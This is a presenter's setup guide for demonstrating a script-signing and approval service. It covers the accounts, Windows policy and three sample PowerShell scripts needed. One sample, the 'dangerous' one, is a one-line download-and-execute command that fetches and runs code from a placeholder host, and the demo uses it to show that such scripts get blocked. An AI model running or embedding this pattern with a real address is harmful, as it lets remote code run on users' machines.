# Demo Playbook 1 - Before you start

## 1.1 What the audience will see

In 15 minutes, you’ll show a harmless script signed automatically, a dangerous one blocked, and a risky one approved by a second person. Then you’ll show the signature breaking when the script changes, and the log of everything that happened.

Two optional extras, for Office macros and for installers, take about three minutes each.

![A script’s journey, and who does what](images/journey.png)

*Figure 1. A script’s journey, and who does what*

## 1.2 Set up, the day before

| Need | Detail |
|----|----|
| Two accounts | One with **Submitter**, one with **Approver** and **Administrator**. Nobody can approve their own script, so one isn’t enough |
| Two browser windows | One signed in as each person. Use separate profiles, so they don’t sign each other out |
| Three scripts | Save the ones below on your desktop |
| A Windows computer | One that trusts the test certificate and runs only signed scripts (`AllSigned`, set by Group Policy), with PowerShell open in your downloads folder. If you don’t have one, use the backup plan |
| Network | Check that you can reach the site from the room you’ll present in |

**Harmless.** Save as `Get-LargeFiles.ps1`:

``` powershell
# Lists the ten largest files in a folder
param([string]$Path = ".")
Get-ChildItem $Path -File -Recurse |
  Sort-Object Length -Descending |
  Select-Object -First 10 Name, Length
```

**Risky.** Save as `Restart-PrintSpooler.ps1`:

``` powershell
# Restarts the print service when jobs get stuck
Restart-Service -Name Spooler
Write-Output "The print service has been restarted"
```

**Dangerous.** Save as `Get-Update.ps1`. It’s safe to have, because the address doesn’t exist:

``` powershell
# Gets the latest update
Invoke-Expression (Invoke-WebRequest "https://example.invalid/update.ps1").Content
```

## 1.3 On the day

1.  Check that your demonstration site signs plain scripts without a reviewer. New sites start with a person reading everything, so you may need SOP 22 to choose `plain`.
2.  Upload the harmless script 10 minutes early, so you have a finished one ready. If you’re showing an installer, upload that then too.
3.  Sign in to both windows again. Sessions last up to an hour.
4.  Close anything private. The audit log and **Users** page show real names.
